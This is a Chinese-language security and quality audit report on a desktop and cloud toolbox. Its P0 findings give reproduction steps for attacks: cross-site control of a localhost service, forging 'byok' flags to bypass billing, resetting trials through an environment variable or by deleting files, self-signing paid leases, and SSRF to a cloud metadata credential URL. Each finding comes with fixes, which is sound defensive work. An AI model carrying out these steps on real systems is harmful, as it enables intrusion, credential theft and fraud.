# 花花工具箱 6.0 全量 44 项功能代码漏洞与业务合理性深度体检报告

> **审计窗口**：M19（只读全量深度审计）  
> **审计基线**：`d:\花花工具箱重构` 当前落地代码（Go 微内核 `services/core-engine`、Web 工作台 `apps/workspace-web/{index.html,app.js,m8.js,m10_overseas.js}`、.NET 10 桌面壳 `apps/desktop-shell/Program.cs`、安装与卸载程序 `packaging/*`）  
> **审计范围**：`internal/catalog/tools.go` 注册的全部 **44 项功能模块**（五大业务域）+ 认证/授权/支付/防破解/WS/桌面壳/打包底座  
> **审计原则**：100% 基于逐行源码静态与契约核验，所有缺陷均附精确文件路径、行号、根因、复现路径与可落地修复方案。

---

## 0. 执行摘要与全局健康度总览

### 0.1 总体统计

| 严重级别 | 数量 | 核心风险画像 |
| :--- | :---: | :--- |
| **P0（阻断 / 安全 / 防破解 / 商业计费 / 崩溃）** | **16 项** | 本地 CORS `*` 跨站控机、两套全平台 0 元白嫖计费绕过、硬编码生产 VIP 卡密/365 天授权码、环境变量伪造机器码与删锚点重置试用、离线租约 TOFU 击穿、SSRF、SVG 存储型 XSS、画布越权提权、支付伪造不可扫二维码、6 大“真扣费假 AI/蜂鸣器”信任危机、游戏大厅并发 Map 写崩溃、JSX 代码注入 |
| **P1（功能 Bug / 并发竞态 / 前后端契约失配 / 泄漏）** | **24 项** | 洛雪快捷播放字段失配、TTS 语速契约错误、大富翁联机断链与租金算错、坦克/FC 假分、多工具点击预览/生成清空用户输入、`oninput` 无防抖破坏中文输入法、桌面壳 `stdout` 管道 4KB 写阻塞死锁、剪映 6.0.1 窄结构体反序列化损毁特效、影策视频 10 秒必超时、云端审片跨成员 404、Multipart 临时文件与大内存 OOM |
| **P2（业务流程合理性 / 降级体验 / 单机云端一致性）** | **14 项** | 生产模式自动写入虚拟演示账本、无 FFmpeg/PS/VoxCPM/831 Cookie 时静默假成功、单机与云端状态割裂无合并、桌宠仅绘极简圆球、剪辑工具手工填目录、长视频任务同步 HTTP 阻塞无进度取消 |
| **合计** | **54 项** | 覆盖全部 44 项工具及底座模块 |

### 0.2 44 项工具健康度分布

| 代码健康度评级 | 数量 | 占比 | 典型代表 |
| :--- | :---: | :---: | :--- |
| `健康` | **2** | 4.5% | 新电脑使用教程、视频顺序重命名 |
| `轻微瑕疵` | **8** | 18.2% | 剧本查看器、文案处理、海外剧榜单分析、个人与团队备忘录、剧集数据日报、今日工作任务、剧集协作台账、831 剧本一键下载 |
| `存在Bug` | **21** | 47.7% | 工具首页、即时聊天 2.0、审片工作台、剧集费用核算、Bug 反馈、NAS 共享、花花剪辑、首帧替换、黑边检测、831 添加剧本/批量分析/资产上传、去字幕工具等 |
| `需重构优化` | **13** | 29.6% | 会员与积分中心、充值与卡密兑换、无限画布、Codex 剪辑、剧集粗剪、剧集制作/分集工作流、剪映一键处理/草稿分集/共享库、831 剧集下载、打戏提示词/BGM/AI 漫剧/封面生成/TTS 配音/音效库、花花桌宠、游戏大厅/影视/Piik、管理员后台 |

> **首席架构师总评**：花花工具箱 6.0 已搭建起非常完整的 44 工具产品版图与双模（单机微内核 + 云端多租户）骨架，但当前处于**“功能壳体高覆盖、商业安全与真实生产引擎尚有关键断层”**阶段。在正式对外商业发售或工作室全员上云前，必须优先清零 **全部 16 项 P0**（特别是计费绕过、防破解后门、伪造不可扫二维码、真扣费假输出、CORS `*` 本地控机与游戏崩溃）及 **高频剪辑/831/桌面壳 P1**。

---

## 1. 全局 44 项功能逐项体检总览表

### 域一：核心工作台（14 项）

| # | 工具 ID | 中文名 | 健康度评级 | 关联问题数 | 核心结论 |
| :-: | :--- | :--- | :---: | :---: | :--- |
| 1 | `home` | 工具首页 | `存在Bug` | 4 | 薪资计时卡午休与暂停重叠双扣且不支持跨夜班次（P1-23）；顶栏「♫ 洛雪音乐」读取 `audioUrl` 契约失配全部无法播放（P1-01）；本地免鉴权 CORS `*` 影响工作台全局（P0-01）；云端模式混入演示数据（P2-01）。 |
| 2 | `membership-center` | 会员与积分中心 | `需重构优化` | 7 | 存在全局 BYOK 零扣费绕过（P0-02）、硬编码免费 VIP 码（P0-04）、一机一码防破解后门（P0-05）、离线租约 TOFU 击穿（P0-06）、低阶卡密降级覆盖高阶年卡与退款进过期桶（P1-12）、指针竞态（P1-09）及全站 POST 刷新风暴（P1-24）。 |
| 3 | `recharge-center` | 充值与卡密兑换 | `需重构优化` | 6 | 支付二维码为 FNV-1a 伪造哈希 SVG 无法扫码（P0-12）；Host 头注入污染 `notify_url`（P0-11）；硬编码免费卡密 `HUAHUA-VIP-2026`（P0-04）；非法回调刷盘驱逐幂等记录（P1-12）；支付轮询定时器未在切页时清理（P1-07）；沙盒/生产边界提示偏弱（P2-10）。 |
| 4 | `yingce-collab-canvas` | 无限画布 (多人协作) | `需重构优化` | 8 | 用户 BYOK 与 `MediaURLs` 存在全回显 SSRF（P0-07）；`/api/v1/yingce/media/` 无鉴权且可渲染 `.svg` 致存储型 XSS（P0-08）；`viewer` 泄露编辑邀请码且 `roomId` 路径穿越（P0-09）；异步视频 10s 必超时且 `volcengine-v4` 签名错误（P1-11）；并发写快照 `.tmp` 与 `failAndRefund` TOCTOU（P1-09）；WS 缺分片与心跳（P1-10）。 |
| 5 | `team-chat` | 即时聊天 2.0 | `存在Bug` | 6 | 裸 `fetch` 上传缺机器码与 401 处理（P1-24）；JWT 拼在 `?token=` 泄露（P1-24）；`allowMemberMentionAll` 未持久化、用户可自设 `Leader`、撤回后附件仍可下载、WAL 永不压缩（P1-22）；WS 慢客户端阻塞全群广播（P1-10）；缺本地缩略图配额（P2-14）。 |
| 6 | `personal-memo` | 个人与团队备忘录 | `轻微瑕疵` | 3 | 搜索框 `oninput` 无防抖全页重绘破坏中文输入法（P1-06）；裸 `fetch` 上传缺机器码与 401 处理（P1-24）；单机与云端备忘录切换后无同步合并（P2-03）。 |
| 7 | `drama-metrics` | 剧集数据日报 | `轻微瑕疵` | 2 | CSV 导出缺少公式注入（`=,+,-,@`）前缀转义（P1-23）；云端模式自动灌入虚构剧集数据（P2-01）。 |
| 8 | `daily-work` | 今日工作任务 | `轻微瑕疵` | 3 | 人员筛选框 `oninput` 无防抖全页重绘丢失焦点（P1-06）；缺少与审片/剧集台账的任务流转闭环（P2-08）；云端自动灌入演示任务（P2-01）。 |
| 9 | `drama-registry` | 剧集协作台账 | `轻微瑕疵` | 2 | 缺少编辑权限边界（普通成员可任意改写全组状态）及删除能力，且与审片/费用核算无数据联动（P2-08）；云端模式带演示数据（P2-01）。 |
| 10 | `review-workspace` | 审片工作台 | `存在Bug` | 4 | 云端模式会话全局共享但视频读上传者私有沙箱，审片人打开必 404 黑屏（P1-19）；任意成员可自行点“核验通过”（P1-19）；`/sandbox/files` 与 `/sandbox/media` 扩展名不一致（P1-21）；缺乏与工作任务流转闭环（P2-08）。 |
| 11 | `cost-ledger` | 剧集费用核算 | `存在Bug` | 4 | 编辑条目漏传 `projectId` 被随机新 ID 覆盖（P1-20）；扫描仅拉取当前用户自己的 831 批次遗漏全团队（P1-20）；缺乏权限控制与删除接口（P1-20）；云端模式预置虚假费用数据（P2-01）。 |
| 12 | `bug-feedback` | Bug 反馈与回执中心 | `存在Bug` | 4 | 上传截图触发全页重绘清空用户已填标题与复现步骤（P1-05）；后端上传漏 `MultipartForm.RemoveAll()` 泄漏临时文件（P1-21）；前端裸 `fetch` 缺机器码与 401 处理（P1-24）；截图下载 URL 未做安全编码（P1-21）。 |
| 13 | `nas-files` | NAS 与共享文件中心 | `存在Bug` | 4 | 上传漏 `MultipartForm.RemoveAll()` 且 128MB 整文件读入内存易致 OOM（P1-21）；`DownloadURL` 未做 `url.QueryEscape` 遇中文/`#`/`%` 下载失败、`Content-Disposition` 未清洗（P1-21）；前端裸 `fetch` 缺机器码与 401 处理（P1-24）。 |
| 14 | `overseas-drama-ranking` | 海外剧榜单分析 | `轻微瑕疵` | 2 | 任意普通用户可调用 `POST /api/v1/overseas-ranking/reset-demo` 清空全团队榜单库（P0-15）；前端表单允许集数 `2000`/均长 `5s` 与后端校验 `≤500`/`≥10s` 冲突（P1-23）。 |

### 域二：剪辑与成片（12 项）

| # | 工具 ID | 中文名 | 健康度评级 | 关联问题数 | 核心结论 |
| :-: | :--- | :--- | :---: | :---: | :--- |
| 15 | `huahua-edit` | 花花剪辑 (分轨时间线) | `存在Bug` | 6 | `Undo/Redo` 快照遗漏 `SeparateBilingualTracks` 与 `GlobalSpeed`（P1-15）；导出剪映草稿将视频轨音量强制置 `0.0`（P1-14）；`demoTimeline` 指针并发竞态（P1-09）；沙箱上传 260MB 读入内存且漏 `RemoveAll()`（P1-21）；手填目录体验差（P2-05）。 |
| 16 | `codex-edit` | Codex 实时剪辑工作台 | `需重构优化` | 5 | 盲信前端 `useByok: true` 跳过 `codex_mcp_edit` 扣费（P0-03）；`ResolveAdjacentDuplicate` 失败忘记回滚状态（P1-15）；所谓对话剪辑实为固定关键词分支而非真实 LLM/MCP（P2-06）；缺单机/云端项目协同（P2-03）。 |
| 17 | `drama-roughcut` | 剧集粗剪 (含海外漫剧) | `需重构优化` | 5 | 盲信前端 `useByok: true` 绕过 `ai_roughcut` 扣费（P0-03）；转入时间线 `TransferRoughCutSession` 传 `probed=nil` 丢弃真实视频信息（P1-13）；无 FFmpeg/FunASR 时降级不透明（P2-02）；同步 HTTP 阻塞无进度取消（P2-13）。 |
| 18 | `production-workflow` | 剧集制作工作流 | `需重构优化` | 4 | 后端忽略 `InputDir` 与已有封面（`absExistingCovers` 为死变量），不调用 FFmpeg，只生成半分辨率纯色 PNG 与空素材占位草稿（P1-13）；无外部工具降级误导（P2-02）；同步阻塞缺进度条（P2-13）；手工填目录（P2-05）。 |
| 19 | `series-workflow` | 剧集分集工作流 | `需重构优化` | 4 | 与 `production-workflow` 共用 `/api/v1/editing/workflow/run` 后端，同样忽略输入目录并仅输出纯色图与占位草稿（P1-13）；缺异步队列与进度回传（P2-13）；路径手填冗余（P2-05）。 |
| 20 | `smart-mix` | 智能混剪 | `存在Bug` | 3 | 导出剪映草稿同样将视频轨音量置 `0.0`（P1-14）；未对接真实 FFmpeg 节拍/镜头切点实拍成片（仅生成方案与草稿，P2-02）；手填媒体与音乐路径冗余（P2-05）。 |
| 21 | `jianying-batch` | 剪映一键处理 | `需重构优化` | 3 | 用窄 Go 结构体反序列化剪映 6.0.1 `draft_content.json` 会永久销毁原草稿的滤镜/特效/贴纸/转场/关键帧，且将字幕样式重置为纯白（P1-14）；目录手工输入易填错（P2-05）。 |
| 22 | `jianying-draft-split` | 剪映草稿分集 | `需重构优化` | 3 | 分集保存同样经窄结构体重写 `draft_content.json`，导致真实剪映工程丢失特效/贴纸/调色/关键帧（P1-14）；长草稿同步执行缺取消与进度反馈（P2-13）。 |
| 23 | `jianying-draft-library` | 剪映草稿共享库 | `需重构优化` | 3 | 归档按 `userID` 沙箱隔离，云端模式下成员 B 无法还原成员 A 上传的草稿，违背“团队共享库”定位（P1-14）；单机与云端草稿库无同步（P2-03）。 |
| 24 | `first-frame` | 首帧封面替换 | `存在Bug` | 4 | 使用 `lt(t,0.04)` 滤镜会在 30/60fps 视频覆盖 2~3 帧且整片重编码（耗时长画质损）（P1-15）；无 FFmpeg 时降级提示不清晰（P2-02）；同步阻塞大批量易超时（P2-13）。 |
| 25 | `video-border-detector` | 视频黑边检测器 | `存在Bug` | 3 | FFmpeg 失败或超时时静默吞错并返回“通过”假阳性（P1-15）；同步扫描多片易卡死（P2-13）；路径需手工录入（P2-05）。 |
| 26 | `video-sequence-rename` | 视频顺序重命名 | `健康` | 2 | 自然排序、冲突检测与原子事务回滚逻辑扎实；仅存在 `os.ReadFile` 整片读入内存计算哈希易致大视频 OOM（P1-21）及目录手填不便（P2-05）。 |

### 域三：831 助手与剧本（6 项）

| # | 工具 ID | 中文名 | 健康度评级 | 关联问题数 | 核心结论 |
| :-: | :--- | :--- | :---: | :---: | :--- |
| 27 | `831-episode-download` | 剧集下载 & 定时续点 | `需重构优化` | 6 | **商业高危**：未向 `w2.831xz.com` 发任何真实请求、伪造 `videoUrl` 却扣除 25 积分/镜（P0-13）；同时前端提供勾选框发送 `byok: true` 直接免扣分（P0-03）；定时启动与持续续点无后台调度器永不自动触发（P1-16）；缺真实 Cookie 托管（P2-07）；云端带演示数据（P2-01）。 |
| 28 | `831-add-script` | 添加剧本 | `存在Bug` | 2 | 点击「🔍 结构化拆章预览」后全页重绘将标题和正文重置为硬编码示例剧本，用户紧接着点保存会丢弃自己的真实剧本（P1-05）；缺与 831 平台双向同步（P2-07）。 |
| 29 | `831-batch-analysis` | 批量分析 | `存在Bug` | 2 | 末秒解析与 7.2 模板校验逻辑扎实，但受限于无真实 831 远端拉取（仅分析本地/演示数据，P2-07），且云端默认预置演示剧本易混淆（P2-01）。 |
| 30 | `831-asset-upload` | 批量上传资产图 | `存在Bug` | 3 | 前端无剧本作品选择下拉框，写死回退 `proj_default`（P1-16）；上传未实际对接 831 远端图床（仅落盘本地模拟记录，P2-07）；大数据体 JSON 64MB 限制下大批量 base64 上传体验待优化（P2-07）。 |
| 31 | `831-script-download` | 831 剧本一键下载 | `轻微瑕疵` | 3 | 导出下载走 `?token=` 泄露 JWT（P1-24）；响应 `Content-Disposition` 文件名未完全清洗（P1-21）；仅导出本地库未拉取 831 在线最新剧本（P2-07）。 |
| 32 | `script-viewer` | 剧本查看器 | `轻微瑕疵` | 2 | 角色分色与跨章搜索功能完整；仅 `runViewerSearch` 缺少 `try/catch` 报错提示，且与云端/831 实时剧本同步欠缺（P2-07）。 |

### 域四：AI 创作与音频（8 项）

| # | 工具 ID | 中文名 | 健康度评级 | 关联问题数 | 核心结论 |
| :-: | :--- | :--- | :---: | :---: | :--- |
| 33 | `combat-prompt` | 打戏提示词 | `需重构优化` | 5 | 后端零 LLM 调用（纯硬编码模板拼接）却扣 `llm_prompt` 真实积分（P0-13）；同时盲信 `byok: true` 跳过扣费（P0-03）；生成后重绘清空用户输入（P1-05）；推送画布存在 Export->Import TOCTOU 覆盖并发编辑（P1-23）。 |
| 34 | `bgm-recommender` | BGM 智能推荐 | `需重构优化` | 5 | 后端仅 3 组关键词 `switch` 却扣 `llm_prompt` 积分（P0-13）；盲信 `byok: true` 免扣费（P0-03）；推荐曲目试听播放的仍是合成蜂鸣音（P1-17）；生成后重绘清空输入（P1-05）。 |
| 35 | `ai-manga-assistant` | AI 漫剧助手 | `需重构优化` | 4 | 后端仅做字符串前缀拼接、零模型调用却扣 `manga_gen` 积分（P0-13）；盲信 `byok: true` 免扣费（P0-03）；生成后重绘清空镜头列表输入（P1-05）；无角色删除/编辑 UI（P2-02）。 |
| 36 | `cover-generator` | 剧集封面生成 | `需重构优化` | 5 | 后端仅画线性渐变色块 PNG 却扣 `image_gen` 积分（P0-13）；盲信 `byok: true` 免扣费（P0-03）；Photoshop `.jsx` 注释未转义换行符存在脚本注入（P0-16）；生成后重绘清空剧名/参数（P1-05）；无 PS 自动检测提示（P2-02）。 |
| 37 | `tts-studio` | TTS 配音 1 & 2 (VoxCPM) | `需重构优化` | 6 | 云端模式禁连自定义 VoxCPM，100% 退化为正弦波电子蜂鸣器却仍扣 `tts_synth` 真实积分并文案宣称“高保真”（P0-13）；盲信 `byok: true` 免扣费（P0-03）；配音 2 语速选择器契约错误完全失效（P1-02）；克隆上传漏 `RemoveAll()`（P1-21）；无 VoxCPM 时降级体验误导（P2-02）。 |
| 38 | `copywriting` | 文案处理 | `轻微瑕疵` | 3 | 纯 Go OpenXML `.docx` 生成与 7.2 提取功能真实可用；但执行后重绘清空原输入框内容（P1-05）；导出 `.docx` 裸 `fetch` 缺机器码与 401 处理（P1-24）。 |
| 39 | `subtitle-removal` | 去字幕工具 | `存在Bug` | 6 | 盲信 `byok: true` 跳过 `video_inpaint` 扣费（P0-03）；预览 `<video>` 使用 `object-fit: cover` 裁剪导致框选坐标与实际擦除像素严重偏移（P1-18）；FFmpeg 60 秒超时过短且 `-c:a copy` 非 MP4 音频易失败（P1-18）；同步阻塞无进度（P2-13）；无 FFmpeg 降级不友好（P2-02）。 |
| 40 | `audio-library` | 音乐音效库 & 洛雪音乐 | `需重构优化` | 5 | `ServeLibraryAudioStream` 从不读取真实本地挂载音频，全部输出 1.8s 合成蜂鸣音，且索引不解析文件路径（P1-17）；搜索框 `oninput` 无防抖破坏中文输入（P1-06）；顶部洛雪弹窗点播契约失配（P1-01）；`StreamURL` 未编码遇特殊字符失效（P1-21）。 |

### 域五：生态与管理（4 项）

| # | 工具 ID | 中文名 | 健康度评级 | 关联问题数 | 核心结论 |
| :-: | :--- | :--- | :---: | :---: | :--- |
| 41 | `desktop-pet` | 花花桌宠 & 鲸鱼娘 | `需重构优化` | 3 | `.NET 10` 原生悬浮窗与浏览器降级层均仅绘制 2~4 个硬编码几何图形，未实际加载 DSH 精灵图集（P2-04）；桌面壳 `stdout` 管道未持续消费存在全局死锁风险（P1-08）；文案写死“43 项工具”（P2-12）。 |
| 42 | `entertainment-suite` | 游戏大厅 / 花花影视 / Piik 共享 | `需重构优化` | 7 | **严重崩溃+隐私漏洞**：斗地主/大富翁并发 Map 读写触发 Go 运行时崩溃（P0-14）；Piik 共享房间无 ACL 可任意窥屏与劫持广播（P0-15）；大富翁大厅不可达且租金算错/可重置刷榜（P1-03）；坦克与 FC 假分数（P1-04）；斗地主选牌狂发 HTTP（P1-06）；俄罗斯方块定时器泄漏、Piik 无停止按钮且建房覆盖 M8 页签（P1-07）。 |
| 43 | `usage-guide` | 新电脑使用教程 | `健康` | 2 | 离线图文教程资源完备可稳定渲染；建议增加“一键环境自检”交互诊断（P2-11）并统一“44 项工具”文案（P2-12）。 |
| 44 | `admin-settings` | 管理员后台 & 环境设置 | `需重构优化` | 6 | 认证层存在首注册管理员接管与锁内 PBKDF2 DoS（P0-10）；`/api/v1/license/handshake` IDOR（P0-15）；门户微信轮询重复泄露 JWT + 改密旧哈希未失效（P0-15）；Host 头注入（P0-11）；高危操作缺二次确认与审计日志（P2-09）。 |

---

## 2. 按严重度分级的精确缺陷与合理性改进清单

---

### 🔴 P0：阻断级安全、防破解、商业计费与运行时崩溃漏洞（16 项）

#### [P0-01] 本机微内核 CORS `*` 通配放行 + 免鉴权导致任意网页跨站接管本机服务
- **精确路径与行号**：
  - `services/core-engine/cmd/core-engine/main.go:1990-2002`（`withCORS` 无条件设置 `Access-Control-Allow-Origin: *`）
  - `services/core-engine/internal/auth/auth.go:521-532`（`mode != "server"` 时完全跳过鉴权）
  - `services/core-engine/internal/ws/ws.go:27-60`（WebSocket 握手未校验 `Origin` 头）
- **问题根因**：本机微内核监听 `127.0.0.1:18660` 且免登录即可拥有 `local-admin` 全权，但 HTTP 响应头无条件放行 `Access-Control-Allow-Origin: *` 且 WS 不校验 `Origin`。用户只要在同一台电脑用浏览器访问任意恶意网页，该网页即可通过 `fetch("http://127.0.0.1:18660/...")` 与 `new WebSocket("ws://127.0.0.1:18660/...")` 自由操控本机微内核。
- **复现路径**：启动本机微内核后，在任意外站页面执行 `fetch("http://127.0.0.1:18660/api/v1/studio/nas/list")` 或调用 `/api/v1/chat/stickers/import-wechat` 传入本地目录、`/api/v1/creation/audio-library/launch-lxmusic` 唤起本地程序、读取 `/api/v1/studio/memos` 与支付/AI 通道配置，均返回 `200 OK`。
- **可落地修复方案**：
  1. 严格收紧 `withCORS`：本机模式仅允许精确匹配 `http://127.0.0.1:<port>` 与 `http://localhost:<port>` 的 `Origin`，拒绝其他外域；云端模式改为从环境变量 `HUAHUA_ALLOWED_ORIGINS` 读取白名单。
  2. 为本机微内核引入启动随机令牌（`HUAHUA_LOCAL_NONCE`），桌面壳注入到 WebView2 页面变量中，所有本机敏感写接口与 WS 握手强制校验 `X-Huahua-Local-Token` 和 `Origin`。

#### [P0-02] 商业计费绕过 #1：用户可一键开启全局 `BYOK` 将平台付费系统通道扣费归零
- **精确路径与行号**：
  - `services/core-engine/cmd/core-engine/main.go:879-892`（`POST /api/v1/membership/byok` 允许任意普通登录用户设置自身 `BYOKEnabled = true`）
  - `services/core-engine/internal/membership/engine.go:880-885`（`ReserveCreditsForChannel` 只要 `u.BYOKEnabled == true` 即把 `required = 0`）
  - `services/core-engine/internal/yingce/tasks.go:228-233`（画布调用 `ScopeSystem` 管理员付费上游通道时同样走 `ReserveCreditsForChannel`）
- **问题根因**：`ReserveCreditsForChannel` 在判断“是否属于用户私有 BYOK 通道”之前，先检查了用户全局标记 `u.BYOKEnabled` 并直接将所需积分清零。结果导致云端任意免费用户只要调用一次 `POST /api/v1/membership/byok` 开启开关，就能免费调用工作室老板配置在 `ScopeSystem` 中的官方昂贵视频/图像/LLM 通道，且绕过所有场景计费！
- **复现路径**：以云端普通免费用户登录 -> `POST /api/v1/membership/byok` Body `{"enabled":true}` -> 在无限画布选择管理员配置的 `ScopeSystem` 商业通道触发 `POST /api/v1/yingce/tasks/generate` -> 实际发出昂贵上游 API 请求但账本扣费 `0`。
- **可落地修复方案**：
  1. 删除 `ReserveCreditsForChannel` 中以全局 `u.BYOKEnabled` 直接免扣费的分支；仅当本次调用**实际路由到该用户自己创建并持有私钥的 `ScopeUser` 通道**（由后端从通道存储中查验 `ch.Scope == ScopeUser && ch.OwnerUserID == userID && ch.APIKeyCipher != ""`）时才允许免扣平台算力分。
  2. 云端模式彻底禁止 `u.BYOKEnabled` 影响任何 `ScopeSystem` 或平台内置场景的计费。

#### [P0-03] 商业计费绕过 #2：7 大高频核心工具盲信客户端请求体 `byok` / `useByok` 布尔值免扣费
- **精确路径与行号**：
  - `services/core-engine/internal/editing/service.go:785,814`（`ExecuteCodexInstruction` 信任 `req.UseByok`）
  - `services/core-engine/internal/editing/roughcut_workflow_mix.go:34,186`（`RunDramaRoughCut` 信任 `req.UseByok`）
  - `services/core-engine/internal/assistant831/service.go:744,816`（`CreateGenerationBatch` 信任 `req.BYOK`）
  - `services/core-engine/internal/creation/service.go:347,719,873,964`（打戏提示词、BGM 推荐、AI 漫剧、封面生成均信任 `req.BYOK`）
  - `services/core-engine/internal/creation/audio_video_docx.go:190,884`（TTS 合成、去字幕均信任 `req.BYOK`）
  - `apps/workspace-web/app.js:7314,10279`（前端甚至在云端模式也公开渲染“BYOK 零扣分”复选框）
- **问题根因**：上述 7+ 个收费接口直接以请求 JSON 中的 `req.BYOK` / `req.UseByok` 决定是否跳过 `membership.ReserveCredits`，服务端既未检查运行模式（云端 vs 本机），也未校验用户是否真的提供了自有通道或本地算力。
- **复现路径**：云端任意用户对 `/api/v1/creation/subtitle-removal` 或 `/api/v1/editing/codex/execute` 等任意接口发送 JSON 附加 `"byok": true` 或 `"useByok": true`，服务端立即执行操作并跳过所有积分扣减。
- **可落地修复方案**：
  1. 在后端统一封装 `billing.ResolveExecutionChannel(mode, userID, requestedChannelID)`：只有在 `mode == "local"` 且调用本地可执行引擎/用户自有 Key，或 `mode == "server"` 且显式绑定经服务端鉴权验证的 `ScopeUser` 私有通道时才免扣算力分；彻底移除客户端任意传入 `byok: true` 的信任逻辑。
  2. 前端在云端模式下隐藏“本机自备凭据免扣分”勾选框，仅允许选择已配置好的自有 BYOK 通道 ID。

#### [P0-04] 生产环境无条件内置硬编码免费 VIP 兑换码与 365 天授权码，且前端直接提供“填入体验码”按钮
- **精确路径与行号**：
  - `services/core-engine/internal/membership/engine.go:197,252,320-328,709-717`（无条件内置 `HUAHUA-VIP-2026`，发放 500 永久积分且将用户标记为付费会员 `HasPaidEntitlement() == true`）
  - `services/core-engine/internal/licensing/engine.go:152-167`（无条件内置 `HHCODE-DEMO-2026-VIP8`，授予 365 天 `pro_yearly`、300 积分与 3 次解绑额度）
  - `apps/workspace-web/app.js:402`（前端弹窗按钮直接执行 `value='HHCODE-DEMO-2026-VIP8'`）
- **问题根因**：开发测试阶段预置的万能体验码被写死在生产初始化路径中，且未通过 `HUAHUA_ENABLE_DEMO_SEED=1` 或开发构建标签隔离。
- **复现路径**：在全新生产云端或单机安装包启动后，任意用户打开「充值与卡密兑换」输入 `HUAHUA-VIP-2026`，或在授权弹窗点击「填入体验码」点击绑定，即可白嫖 365 天年卡会员 + 800 积分。
- **可落地修复方案**：
  1. 彻底移除生产代码中的硬编码免费 VIP 码与演示激活码，仅在显式环境变量 `HUAHUA_DEV_SEED=true` 且非生产构建（`!release` build tag）下才允许注入。
  2. 移除 `apps/workspace-web/app.js:402` 的“填入体验码”按钮；如确需试用，统一由后台生成一次性、绑定特定批次与短效期的运营体验码。

#### [P0-05] 一机一码防破解防线多处击穿：环境变量可直改机器码/锚点目录、删锚点重置试用、服务端信可伪造 Header
- **精确路径与行号**：
  - `services/core-engine/internal/licensing/machine.go:57-70`（生产环境读取 `HUAHUA_TEST_MACHINE_ID` 直接覆写硬件机器码）
  - `services/core-engine/internal/licensing/machine.go:188-190`（生产环境读取 `HUAHUA_LICENSE_ANCHOR_DIR` 重定向高水位锚点目录）
  - `services/core-engine/internal/licensing/machine.go:331-333`（当锚点文件与 `licensing_state_v6.json` 同被删除时，`os.ErrNotExist` 判定 `tampered=false, maxUsed=0` 重置试用）
  - `services/core-engine/internal/licensing/engine.go:225-243`（服务端回退机器码依赖易伪造的 `X-Huahua-Machine-Id` / `X-Forwarded-For` / `User-Agent`）
  - `apps/workspace-web/app.js:99-117`（浏览器模式机器码随机生成存在 `localStorage`，清除缓存即刷新）
- **问题根因**：测试钩子（`HUAHUA_TEST_MACHINE_ID`、`HUAHUA_LICENSE_ANCHOR_DIR`）直接留在正式生产构建中，未用 Go `//go:build test` 隔离；本地单文件锚点无注册表/DPAPI 多副本冗余；云端未强制使用原生硬件签名的机器指纹。
- **复现路径**：Windows 命令行设置 `$env:HUAHUA_TEST_MACHINE_ID="HHM-FREE-0001-0001-0001"` 启动软件即可无限重置 10 次免费试用；或直接删除 `%APPDATA%\HuahuaDeviceAnchor\hw_trial_anchor_v6.sig` 与数据目录 `licensing_state_v6.json` 即恢复满血试用。
- **可落地修复方案**：
  1. 将 `HUAHUA_TEST_MACHINE_ID` 与 `HUAHUA_LICENSE_ANCHOR_DIR` 移至 `//go:build testing` 文件或测试内部 setter，正式发布二进制零环境变量覆盖入口。
  2. 本地高水位锚点采用**多副本交叉校验**（`%APPDATA%` + `%PROGRAMDATA%` + Windows 注册表 `HKCU\Software\...` + DPAPI 加密绑定本机），任一副本缺失而其他副本存在即触发防篡改告警并按最高水位计费。
  3. 云端模式不再以 `X-Huahua-Machine-Id` 作为可信试用凭据，改为按实名/绑定手机号账号维度限次，桌面客户端上报机器码必须附带硬件私钥挑战签名（Challenge-Response）。

#### [P0-06] 离线会员租约（OfflineLease）防篡改被 TOFU 与配置清除接口击穿，缺机器绑定与时钟回拨防护
- **精确路径与行号**：
  - `services/core-engine/internal/membership/lease.go:198-218,367-379,634-646`
  - `services/core-engine/cmd/core-engine/main.go:800-865`（`/api/v1/membership/lease/config` 与 `/api/v1/membership/lease/import`）
  - `apps/workspace-web/app.js:1451-1482`（前端直接允许用户修改/清空 `trustedPublicKey`）
- **问题根因**：当 `HUAHUA_LEASE_PUBLIC_KEY` 未编译固化时，本机微内核默认采用 TOFU（信任首次传入公钥），且 `/api/v1/membership/lease/config` 允许用户把 `trustedPublicKey` 置空后再导入自己生成的 Ed25519 公钥和自签 `studio_flagship` 旗舰版租约；同时租约载荷不含 `machineId`（一签全网共享）且不记录高水位时间戳（改系统时间即可永久续命）。
- **复现路径**：调用 `POST /api/v1/membership/lease/config` 传 `{"trustedPublicKey":""}` -> 用自生成 Ed25519 密钥签发 30 天 `studio_flagship` 租约 -> `POST /api/v1/membership/lease/import` 传入租约与自生成公钥 -> 本机立即获得旗舰会员全部权益。
- **可落地修复方案**：
  1. 将官方生产 Ed25519 公钥通过 `-ldflags` 编译硬编码进二进制，禁止运行时通过 HTTP API 置空或替换为任意非官方公钥。
  2. 租约载荷增加 `machineId` 字段并强制与本机硬件指纹比对一致，防止单份离线租约分发给多台电脑。
  3. 持久化记录“最近校验单调高水位时间（`lastVerifiedUnix`）”，若检测到系统时间回拨超过 5 分钟直接令离线租约失效并要求联网重签。

#### [P0-07] 影策画布用户 BYOK 通道与上游 `MediaURLs` 存在全响应回显 SSRF
- **精确路径与行号**：
  - `services/core-engine/internal/yingce/channels.go:189-246`（允许任意认证用户保存任意 `BaseURL`，无内网/环回/元数据 IP 校验）
  - `services/core-engine/internal/yingce/tasks.go:497-501,616-628`（服务端代表用户发起 HTTP 请求并直接将响应原文回写到 `task.TextContent`，且直接拉取上游返回的任意 `MediaURLs` 落地到本地媒体目录）
- **问题根因**：云端部署模式下，任何注册用户都能创建一个 `ScopeUser` 通道指向 `http://169.254.169.254/latest/meta-data/`、`http://127.0.0.1:6379` 或企业内网服务；任务执行器既未对解析后的 IP 做私有网段拦截，也未禁止 HTTP 302 重定向到内网，最终通过 `task.TextContent` 或媒体拉取接口把内网敏感信息完整回传给攻击者。
- **复现路径**：云端普通用户调用 `POST /api/v1/yingce/channels` 设置 `baseUrl: "http://169.254.169.254/latest/meta-data/iam/security-credentials/"` -> 触发 `POST /api/v1/yingce/tasks/generate` -> 通过 WS/节点状态读取服务器返回的云主机元数据。
- **可落地修复方案**：
  1. 在 `internal/yingce` 实现带自定义 `DialContext` 的安全 `http.Client`：解析 DNS 后严格拒绝 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`::1`、`fc00::/7`、`fe80::/10` 及非 `http/https` 协议，并禁用跨私有网段自动重定向（防止 DNS Rebinding 与 302 绕过）。
  2. 对上游返回的 `MediaURLs` 落地下载复用同一套 SSRF 防护客户端并限制最大体积与内容类型魔数。

